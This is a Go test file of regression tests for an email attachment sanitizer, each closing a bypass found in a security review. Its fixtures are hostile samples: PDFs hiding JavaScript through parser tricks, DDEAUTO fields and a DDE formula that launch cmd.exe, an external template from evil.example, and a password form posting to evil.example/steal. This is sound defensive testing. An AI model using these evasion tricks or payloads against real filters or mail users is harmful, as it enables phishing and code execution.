package shield

// Regression tests for the mail shield review of December 2026. Each one was
// a way past the shield; the test name says which finding it closes.

import (
	"archive/zip"
	"bytes"
	"compress/flate"
	"compress/zlib"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"hash/adler32"
	"hash/crc32"
	"image"
	"image/png"
	"io"
	"mime/quotedprintable"
	"net/textproto"
	"strings"
	"testing"

	"golang.org/x/image/tiff"
)

func zlibBest(s string) []byte {
	var z bytes.Buffer
	w, _ := zlib.NewWriterLevel(&z, zlib.BestCompression)
	_, _ = w.Write([]byte(s))
	_ = w.Close()
	return z.Bytes()
}

func unzlib(b []byte) string {
	r, err := zlib.NewReader(bytes.NewReader(b))
	if err != nil {
		return ""
	}
	p, _ := io.ReadAll(r)
	return string(p)
}

const jsObj = "1 0 <</S/JavaScript/JS(app.alert(1))>>"

// noScript fails unless the PDF was refused, or no reader-visible JavaScript
// is left in it, plain or in its first stream.
func noScript(t *testing.T, in string) {
	t.Helper()
	got, st := pdf([]byte(in))
	if st == pdfBroken {
		return
	}
	if len(got) != len(in) {
		t.Fatalf("the size changed")
	}
	if bytes.Contains(got, []byte("/JavaScript")) || bytes.Contains(got, []byte("/JS(")) {
		t.Fatalf("plain JavaScript left, status %d", st)
	}
	if i := bytes.Index(got, []byte("stream\n")); i >= 0 && strings.Contains(unzlib(got[i+7:]), "/JavaScript") {
		t.Fatalf("JavaScript left in the object stream, status %d", st)
	}
	if st != pdfCleaned {
		t.Fatalf("status %d, want cleaned", st)
	}
}

// C1: the word stream inside a string no longer hides the objects after it.
func TestReviewC1StreamWordInString(t *testing.T) {
	noScript(t, "%PDF-1.7\n1 0 obj\n<</Type/Catalog/Title(>>stream\n)/OpenAction<</S/JavaScript/JS(app.alert(1))>>/Subject(endstream)>>\nendobj\n")
	noScript(t, "%PDF-1.7\n%>>stream\n1 0 obj\n<</OpenAction<</S/JavaScript/JS(a)>>>>\nendobj\n% endstream\n")
	noScript(t, "%PDF-1.7\n1 0 obj\n<</T<3e3e>/OpenAction<</S/JavaScript/JS(a)>>>>\nendobj\n")
}

// H1: an object stream is found by its tokens, whatever the dictionary holds.
func TestReviewH1ObjStmFound(t *testing.T) {
	z := zlibBest(jsObj)
	noScript(t, fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/Producer(myobj)/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(z), z))
	noScript(t, fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode%s/Length %d>>\nstream\n%s\nendstream\nendobj\n", strings.Repeat(" ", 2100), len(z), z))
	// Readers load an object stream by /N and /First, with or without /Type.
	noScript(t, fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(z), z))
	// A length kept in an object of its own.
	noScript(t, fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length 6 0 R>>\nstream\n%s\nendstream\nendobj\n6 0 obj\n%d\nendobj\n", z, len(z)))
}

// H2: the stream ends where /Length says, and a cut object stream is refused.
func TestReviewH2FakeEndstream(t *testing.T) {
	first := []byte("2 0 (endstream) ")
	rest := " " + jsObj
	var raw bytes.Buffer
	raw.Write([]byte{0x78, 0x01})
	raw.WriteByte(0x00) // a stored block, not the last one
	_ = binary.Write(&raw, binary.LittleEndian, uint16(len(first)))
	_ = binary.Write(&raw, binary.LittleEndian, ^uint16(len(first)))
	raw.Write(first)
	fw, _ := flate.NewWriter(&raw, flate.BestCompression)
	_, _ = fw.Write([]byte(rest))
	_ = fw.Close()
	_ = binary.Write(&raw, binary.BigEndian, adler32.Checksum(append(append([]byte{}, first...), rest...)))
	z := raw.Bytes()
	noScript(t, fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 2/First 8/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(z), z))

	cut := zlibBest(jsObj + strings.Repeat(" padding", 50))
	cut = cut[:len(cut)/2]
	in := fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(cut), cut)
	if _, st := pdf([]byte(in)); st != pdfBroken {
		t.Errorf("a cut object stream gave status %d", st)
	}
}

// H3: only an /Encrypt key in a trailer or a cross-reference stream locks a
// PDF, and an object stream that unpacks is checked even then.
func TestReviewH3FakeEncrypt(t *testing.T) {
	z := zlibBest(jsObj)
	noScript(t, fmt.Sprintf("%%PDF-1.7\n%%/Encrypt\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(z), z))
	noScript(t, fmt.Sprintf("%%PDF-1.7\n1 0 obj\n<</Title(/Encrypt)>>\nendobj\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(z), z))
	in := fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\ntrailer\n<</Root 1 0 R/Encrypt 9 0 R>>\n", len(z), z)
	got, st := pdf([]byte(in))
	if st != pdfLocked || strings.Contains(unzlib(got[bytes.Index(got, []byte("stream\n"))+7:]), "/JavaScript") {
		t.Errorf("an object stream that unpacks was left in a locked PDF: %d", st)
	}
	// Truly encrypted data does not unpack, and is passed on with a note.
	enc := fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length 16>>\nstream\n%s\nendstream\nendobj\ntrailer\n<</Root 1 0 R/Encrypt 9 0 R>>\n", "\x9a\x13\xf0\x01\xee\x42\x77\x10\x08\x99\xab\xcd\xef\x01\x23\x45")
	if _, st := pdf([]byte(enc)); st != pdfLocked {
		t.Errorf("an encrypted PDF gave status %d", st)
	}
}

// Plain objects written inside encoded stream data are refused, because a
// reader parses an object wherever its table points.
func TestReviewObjectInsideEncodedData(t *testing.T) {
	data := "\xff\xd8\xff 7 0 obj <</S/JavaScript/JS(a)>> endobj \xff\xd9"
	in := fmt.Sprintf("%%PDF-1.7\n4 0 obj\n<</Subtype/Image/Filter/DCTDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", len(data), data)
	if _, st := pdf([]byte(in)); st != pdfBroken {
		t.Errorf("status %d", st)
	}
}

// A filter or length behind a reference that can't be read here, or an
// object stream with a filter not read here, is not taken on trust.
func TestReviewObjStmOddFilter(t *testing.T) {
	z := zlibBest(jsObj)
	for _, f := range []string{"/Filter 9 0 R", "/Filter/LZWDecode", "/Filter[/ASCIIHexDecode/FlateDecode]", "/Filter/FlateDecode/DecodeParms<</Predictor 12>>"} {
		in := fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4%s/Length %d>>\nstream\n%s\nendstream\nendobj\n", f, len(z), z)
		if _, st := pdf([]byte(in)); st != pdfBroken {
			t.Errorf("%s: status %d", f, st)
		}
	}
	// A length that can't be proven: the stream is unpacked from its start.
	in := fmt.Sprintf("%%PDF-1.7\n5 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length 8 0 R>>\nstream\n%s\nendstream\nendobj\n", z)
	if _, st := pdf([]byte(in)); st != pdfBroken {
		t.Errorf("unproven length: status %d", st)
	}
}

// Ordinary PDFs are not changed, and pictures inside them are left alone.
func TestReviewHarmlessPDFUnchanged(t *testing.T) {
	page := zlibBest("BT /F1 12 Tf 72 712 Td (Hello, the invoice is attached) Tj ET")
	img := zlibBest(strings.Repeat("\x01\x02\x03/JS\x00", 1000)) // pixel bytes that happen to spell a name
	in := fmt.Sprintf("%%PDF-1.7\n1 0 obj\n<</Type/Catalog/Pages 2 0 R>>\nendobj\n3 0 obj\n<</Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n4 0 obj\n<</Type/XObject/Subtype/Image/Width 10/Height 10/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\ntrailer\n<</Root 1 0 R>>\n%%%%EOF\n",
		len(page), page, len(img), img)
	got, st := pdf([]byte(in))
	if st != pdfClean || string(got) != in {
		t.Errorf("a harmless PDF was changed: status %d", st)
	}
}

// One PDF can't make the cleaner unpack without end.
func TestReviewPDFInflateBudget(t *testing.T) {
	z := zlibBest(strings.Repeat(" ", 30<<20))
	var b bytes.Buffer
	b.WriteString("%PDF-1.7\n")
	for i := 0; i < 5; i++ {
		fmt.Fprintf(&b, "%d 0 obj\n<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream\nendobj\n", i+5, len(z), z)
	}
	if _, st := pdf(b.Bytes()); st != pdfBroken {
		t.Errorf("status %d", st)
	}
}

func docxOut(t *testing.T, files ...string) (map[string]string, *Report) {
	t.Helper()
	_, got, r := one(t, "a.docx", "application/octet-stream", zipOf(files...))
	zr, err := zip.NewReader(bytes.NewReader(got), int64(len(got)))
	if err != nil {
		t.Fatal(err, r.Notes)
	}
	out := map[string]string{}
	for _, f := range zr.File {
		rc, _ := f.Open()
		b, _ := io.ReadAll(rc)
		out[f.Name] = string(b)
	}
	return out, r
}

const ct2 = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`

// H4: a ">" inside an attribute value no longer ends a relationship early.
func TestReviewH4RelsGreaterThan(t *testing.T) {
	rel := `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1>" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>`
	out, _ := docxOut(t, "[Content_Types].xml", ct2, "word/document.xml", `<w:document xmlns:w="w"><w:t>Hi</w:t></w:document>`, "word/_rels/settings.xml.rels", rel)
	if strings.Contains(out["word/_rels/settings.xml.rels"], "evil.example") {
		t.Errorf("outside template kept: %s", out["word/_rels/settings.xml.rels"])
	}
}

// M1: fields and formulas under another namespace prefix are found.
func TestReviewM1Prefixes(t *testing.T) {
	doc := `<x:document xmlns:x="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><x:r><x:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</x:instrText></x:r></x:document>`
	if out, _ := docxOut(t, "[Content_Types].xml", ct2, "word/document.xml", doc); strings.Contains(out["word/document.xml"], "DDEAUTO") {
		t.Error("DDEAUTO kept under prefix x:")
	}
	sheet := `<x:worksheet xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><x:sheetData><x:row><x:c r="A1"><x:f>cmd|'/c calc'!A0</x:f></x:c></x:row></x:sheetData></x:worksheet>`
	if out, _ := docxOut(t, "[Content_Types].xml", ct2, "xl/worksheets/sheet1.xml", sheet); strings.Contains(out["xl/worksheets/sheet1.xml"], "cmd|") {
		t.Error("DDE formula kept under prefix x:")
	}
}

// M2: a part is checked by its content type, whatever it is called.
func TestReviewM2PartName(t *testing.T) {
	ct := strings.Replace(ct2, "/word/document.xml", "/word/document.dat", 1)
	doc := `<w:document xmlns:w="w"><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:document>`
	if out, _ := docxOut(t, "[Content_Types].xml", ct, "word/document.dat", doc); strings.Contains(out["word/document.dat"], "DDEAUTO") {
		t.Error("DDEAUTO kept in word/document.dat")
	}
	// A font is binary, though "openxmlformats" is in its type.
	font := "\x00\x01\x00\x00" + strings.Repeat("\x00\x10", 50)
	fct := strings.Replace(ct2, "</Types>", `<Default Extension="odttf" ContentType="application/vnd.openxmlformats-officedocument.obfuscatedFont"/></Types>`, 1)
	if out, r := docxOut(t, "[Content_Types].xml", fct, "word/document.xml", `<w:document xmlns:w="w"/>`, "word/fonts/font1.odttf", font); out["word/fonts/font1.odttf"] != font || len(r.Notes) != 0 {
		t.Errorf("a document with a font was changed: %+v", r.Notes)
	}
}

// H5: a page never keeps its name unless it was rebuilt as a page.
func TestReviewH5PagesAreRebuilt(t *testing.T) {
	d := []byte(strings.Repeat("\x01", 200) + `<form action="https://evil.example/steal"><input name=p type=password></form><script>alert(1)</script>`)
	h, got, _ := one(t, "invoice.html", "text/html", d)
	if bytes.Contains(got, []byte("<script")) || bytes.Contains(got, []byte("<form")) || bytes.Contains(got, []byte("<input")) {
		t.Errorf("binary looking page passed: %s %s", h, got)
	}
	odt := zipOf("mimetype", "application/vnd.oasis.opendocument.text", "content.xml", "<a/>", "<script>alert(1)</script>.txt", "x")
	h, _, _ = one(t, "invoice.html", "application/octet-stream", odt)
	if cd := h.Get("Content-Disposition"); !strings.Contains(cd, "invoice.odt") || !strings.HasPrefix(h.Get("Content-Type"), "application/vnd.oasis.opendocument.text;") {
		t.Errorf("OpenDocument file kept a page name: %s / %s", h.Get("Content-Type"), cd)
	}
	odt = zipOf("mimetype", "text/html", "content.xml", "<a/>")
	if h, _, _ = one(t, "a.zip", "application/octet-stream", odt); strings.Contains(h.Get("Content-Type"), "html") {
		t.Errorf("a made up OpenDocument type was believed: %s", h.Get("Content-Type"))
	}
	for name, want := range map[string]string{"a.xsl": ".txt", "a.xhtml": ".html", "b.svgz": ".bin"} {
		data := []byte(`<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"/>`)
		if name == "b.svgz" {
			data = []byte("\x1f\x8b\x08\x00binary")
		}
		h, _, r := one(t, name, "application/octet-stream", data)
		if name == "b.svgz" && len(r.Withheld()) == 1 {
			continue // since round 2 a gzip file that can't be read is taken out (N5), which keeps no name at all
		}
		if !strings.HasSuffix(strings.TrimSuffix(h.Get("Content-Disposition"), `"`), want) {
			t.Errorf("%s: %s", name, h.Get("Content-Disposition"))
		}
	}
	inv := `<?xml version="1.0"?><Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"><ID>1</ID></Invoice>`
	if h, got, r := one(t, "invoice.xml", "text/xml", []byte(inv)); string(got) != inv || !strings.Contains(h.Get("Content-Disposition"), "invoice.xml") || len(r.Notes) != 0 {
		t.Errorf("a plain XML invoice was changed: %s %+v", h, r.Notes)
	}
	page := "<html><body>" + strings.Repeat("<p>x</p>", maxText/8+10) + "</body></html>"
	if h, _, _ := one(t, "big.html", "text/html", []byte(page)); !strings.Contains(h.Get("Content-Disposition"), "big.txt") {
		t.Errorf("a page too large to rebuild: %s", h.Get("Content-Disposition"))
	}
}

// H6: a signed label no longer brings back a picture's original bytes or a
// remote load.
func TestReviewH6SignedGetsTheCleanCopy(t *testing.T) {
	var b bytes.Buffer
	_ = png.Encode(&b, image.NewRGBA(image.Rect(0, 0, 4, 4)))
	pic := b.Bytes()
	chunk := []byte("\x00\x00\x00\x07zzZzPAYLOAD")
	chunk = binary.BigEndian.AppendUint32(chunk, crc32.ChecksumIEEE(chunk[4:]))
	pic = append(append(append([]byte{}, pic[:33]...), chunk...), pic[33:]...)
	body := "--b\r\nContent-Type: text/plain\r\n\r\nHello\r\n--b\r\nContent-Type: image/png; name=a.png\r\nContent-Disposition: attachment; filename=a.png\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
		base64.StdEncoding.EncodeToString(pic) + "\r\n--b\r\nContent-Type: application/pgp-signature\r\n\r\n-----BEGIN PGP SIGNATURE-----\r\n--b--\r\n"
	h := textproto.MIMEHeader{"Content-Type": {`multipart/signed; boundary=b; protocol="application/pgp-signature"`}}
	_, o, r, err := Clean(h, []byte(body), Options{})
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(o, []byte(base64.StdEncoding.EncodeToString(pic)[:60])) || !r.Lossy() {
		t.Error("the original picture went through")
	}
	for _, page := range []string{`<link rel=stylesheet href="https://evil.example/t.css">Hello`, `<table background="https://evil.example/t.gif"><tr><td>Hello</td></tr></table>`,
		`<img src="cid:a@b" srcset="https://evil.example/t.gif 1x">Hello`, `<base href="https://evil.example/">Hello`} {
		body := "--b\r\nContent-Type: text/html\r\n\r\n" + page + "\r\n--b\r\nContent-Type: application/pgp-signature\r\n\r\n-----BEGIN PGP SIGNATURE-----\r\n--b--\r\n"
		_, o, _, err := Clean(h, []byte(body), Options{})
		if err != nil || bytes.Contains(o, []byte("evil.example")) {
			t.Errorf("signed mail kept %s", page)
		}
	}
}

// M4: one part that can't be read is taken out, and the rest goes on.
func TestReviewM4PerPart(t *testing.T) {
	inner := "Content-Type: text/plain\r\n\r\nhello"
	for i := 0; i < 6; i++ {
		inner = fmt.Sprintf("Subject: fw %d\r\nContent-Type: multipart/mixed; boundary=m%d\r\n\r\n--m%d\r\nContent-Type: multipart/alternative; boundary=a%d\r\n\r\n--a%d\r\nContent-Type: text/plain\r\n\r\nsee below %d\r\n--a%d--\r\n--m%d\r\nContent-Type: message/rfc822\r\n\r\n%s\r\n--m%d--\r\n", i, i, i, i, i, i, i, i, inner, i)
	}
	m := strings.SplitN(inner, "\r\n\r\n", 2)
	h := textproto.MIMEHeader{"Content-Type": {strings.TrimPrefix(strings.Split(m[0], "\r\n")[1], "Content-Type: ")}}
	_, o, r, err := Clean(h, []byte(m[1]), Options{})
	if err != nil || !bytes.Contains(o, []byte("see below 5")) || len(r.Withheld()) == 0 {
		t.Errorf("six attached mails: %v %+v", err, r.Notes)
	}
	odd := "--b\r\nContent-Type: text/plain\r\n\r\nkeep me\r\n--b\r\nContent-Type: application/pdf; name=a.pdf\r\nContent-Transfer-Encoding: x-uuencode\r\n\r\nbegin 644 a.pdf\r\n--b\r\nContent-Type: multipart/mixed\r\n\r\nno boundary\r\n--b--\r\n"
	_, o, r, err = Clean(textproto.MIMEHeader{"Content-Type": {"multipart/mixed; boundary=b"}}, []byte(odd), Options{})
	if err != nil || !bytes.Contains(o, []byte("keep me")) || len(r.Withheld()) != 2 {
		t.Errorf("odd parts: %v %+v", err, r.Notes)
	}
	big := strings.Repeat("a long line of text\n", maxText/20+100)
	lh, o, r, err := Clean(textproto.MIMEHeader{"Content-Type": {"text/plain"}}, []byte(big), Options{})
	if err != nil || !strings.Contains(lh.Get("Content-Disposition"), "message.txt") || string(decode64(o)) != big || r.Lossy() {
		t.Errorf("long text: %v %+v", err, r.Notes)
	}
}

// M6: pictures phones send are drawn again here, and Office files without
// macros are passed on.
func TestReviewM6NoNeedlessHolds(t *testing.T) {
	var b bytes.Buffer
	if err := tiff.Encode(&b, image.NewRGBA(image.Rect(0, 0, 8, 8)), nil); err != nil {
		t.Fatal(err)
	}
	for _, opt := range []Options{{}, {Room: true}} {
		h, ab := attach("scan.tiff", "image/tiff", b.Bytes())
		oh, _, r, err := Clean(h, ab, opt)
		if err != nil || oh.Get("Content-Type") != `image/png; name=scan.png` || len(r.Room) != 0 || r.Lossy() {
			t.Errorf("TIFF: %v %s %+v", err, oh.Get("Content-Type"), r.Notes)
		}
	}
	xlsb := zipOf("[Content_Types].xml", ct2, "xl/workbook.bin", "\x83\x01\x00")
	if h, _, r := one(t, "sales.xlsb", "application/octet-stream", xlsb); !strings.Contains(h.Get("Content-Disposition"), "sales.xlsb") || len(r.Withheld()) != 0 {
		t.Errorf("xlsb without macros: %s %+v", h, r.Notes)
	}
	xlam := zipOf("[Content_Types].xml", ct2, "xl/vbaProject.bin", "x")
	if _, _, r := one(t, "tool.xlam", "application/octet-stream", xlam); len(r.Withheld()) != 1 {
		t.Errorf("add-in with macros: %+v", r.Notes)
	}
}

// L3: base64 written in padded pieces is read whole.
func TestReviewL3Base64Pieces(t *testing.T) {
	b := []byte(base64.StdEncoding.EncodeToString([]byte("ab")) + "\r\n" + base64.StdEncoding.EncodeToString([]byte("cdef")))
	if got := decode64(b); string(got) != "abcdef" {
		t.Errorf("%q", got)
	}
	if got := decode64([]byte(base64.StdEncoding.EncodeToString([]byte("hello world")))); string(got) != "hello world" {
		t.Errorf("%q", got)
	}
}

// L4: a page too broken to rebuild keeps the banner.
func TestReviewL4BannerOnBrokenPage(t *testing.T) {
	page := strings.Repeat("<div>", 600) + "words"
	_, o, _, err := Clean(textproto.MIMEHeader{"Content-Type": {"text/html"}}, []byte(page), Options{Banner: "NOTE release abc"})
	if err != nil || !bytes.Contains(decodeQP(o), []byte("NOTE release abc")) {
		t.Errorf("%v %s", err, o)
	}
}

// L5: old Office stream names are compared without case.
func TestReviewL5OLECase(t *testing.T) {
	entry := func(n string) []byte {
		e := make([]byte, 128)
		for i := 0; i < len(n); i++ {
			e[2*i] = n[i]
		}
		e[64] = byte(2*len(n) + 2)
		return e
	}
	doc := append([]byte("\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"), make([]byte, 120)...)
	doc = append(append(doc, entry("WordDocument")...), entry("_vba_project")...)
	if _, _, r := one(t, "a.doc", "application/msword", doc); len(r.Withheld()) != 1 {
		t.Errorf("macros under lower case names passed: %+v", r.Notes)
	}
}

// The banner goes into the rebuilt text without cleaning the mail again.
func TestReviewWithBanner(t *testing.T) {
	in := "--b\r\nContent-Type: multipart/alternative; boundary=a\r\n\r\n--a\r\nContent-Type: text/plain\r\n\r\nplain words\r\n--a\r\nContent-Type: text/html\r\n\r\n<p>html words</p>\r\n--a--\r\n--b\r\nContent-Type: text/plain; name=n.txt\r\nContent-Disposition: attachment; filename=n.txt\r\n\r\nfile words\r\n--b--\r\n"
	h, o, _, err := Clean(textproto.MIMEHeader{"Content-Type": {"multipart/mixed; boundary=b"}}, []byte(in), Options{})
	if err != nil {
		t.Fatal(err)
	}
	bh, bo := WithBanner("[AliasZero] NOTE", "", h, o)
	got := string(decodeQP(bo))
	if strings.Count(got, "[AliasZero] NOTE") != 2 || !strings.Contains(got, "plain words") || !strings.Contains(got, "html words") || !strings.HasPrefix(bh.Get("Content-Type"), "multipart/mixed") {
		t.Errorf("%s", got)
	}
	if !strings.Contains(string(bo), base64.StdEncoding.EncodeToString([]byte("file words"))) {
		t.Error("the file was changed")
	}
	enc := textproto.MIMEHeader{"Content-Type": {`multipart/encrypted; boundary=e; protocol="application/pgp-encrypted"`}}
	if eh, eo := WithBanner("NOTE", "", enc, []byte("x")); eh.Get("Content-Type") != enc.Get("Content-Type") || string(eo) != "x" {
		t.Error("an encrypted mail was changed")
	}
	ph, pb := attach("a.pdf", "application/pdf", []byte("%PDF-1.4\n"))
	if _, fo := WithBanner("NOTE", "", ph, pb); !bytes.Contains(decodeQP(fo), []byte("NOTE")) {
		t.Error("a mail that is only a file got no banner")
	}
}

func decodeQP(b []byte) []byte {
	out, _ := io.ReadAll(quotedprintable.NewReader(bytes.NewReader(b)))
	return out
}

func FuzzReviewPieces(f *testing.F) {
	f.Add([]byte("<svg xmlns='http://www.w3.org/2000/svg'><use href='#a'/></svg>"))
	f.Add([]byte("BEGIN:VCALENDAR\nATTACH:x\nEND:VCALENDAR"))
	f.Add([]byte("\xff\xd8\xff\xe1\x00\x20Exif\x00\x00MM\x00\x2a\x00\x00\x00\x08\x00\x01\x01\x12\x00\x03"))
	f.Add([]byte("GIF89a\x01\x00\x01\x00\x80\x00\x00"))
	f.Add([]byte("II*\x00\x08\x00\x00\x00\x00\x00"))
	f.Add([]byte("RIFF\x00\x00\x00\x00WEBPVP8 "))
	f.Add(zipOf("[Content_Types].xml", ctypes, "word/document.xml", "<a/>", "word/_rels/document.xml.rels", "<Relationship Target='x' TargetMode='External'/>"))
	f.Add(zipOf("mimetype", "application/vnd.oasis.opendocument.text", "content.xml", "<a/>"))
	f.Add([]byte("--b\r\nContent-Type: text/html\r\n\r\n<body>x\r\n--b--\r\n"))
	f.Fuzz(func(t *testing.T, b []byte) {
		_, _, _ = svg(string(b))
		_, _ = (&cleaner{rep: &Report{}, opt: Options{Start: startReply}}).calendar(string(b))
		_ = orientation(b)
		_ = frames(b)
		_ = sniff(b)
		_, _ = rtfFields(b)
		_, _ = vcard(string(b))
		_ = dataSources(b, map[string]bool{})
		_, _ = (&cleaner{rep: &Report{}, opt: Options{Start: startReply}}).rtf(b, map[string]bool{})
		_ = oleName(b, "WordDocument")
		_ = oneTIFFPage(b)
		_, _, _ = disarmStream(b, b)
		_ = scanPDF(b)
		_, _ = WithBanner("note", "", textproto.MIMEHeader{"Content-Type": {"multipart/mixed; boundary=b"}}, b)
		c := &cleaner{rep: &Report{}}
		for _, n := range []string{"a.docx", "a.zip", "a.ics", "a.svg", "a.bin", "a.doc", "a.html", "a.xml", "a.tif"} {
			_, _ = c.rebuild(n, "application/octet-stream", "", b, 0)
		}
	})
}
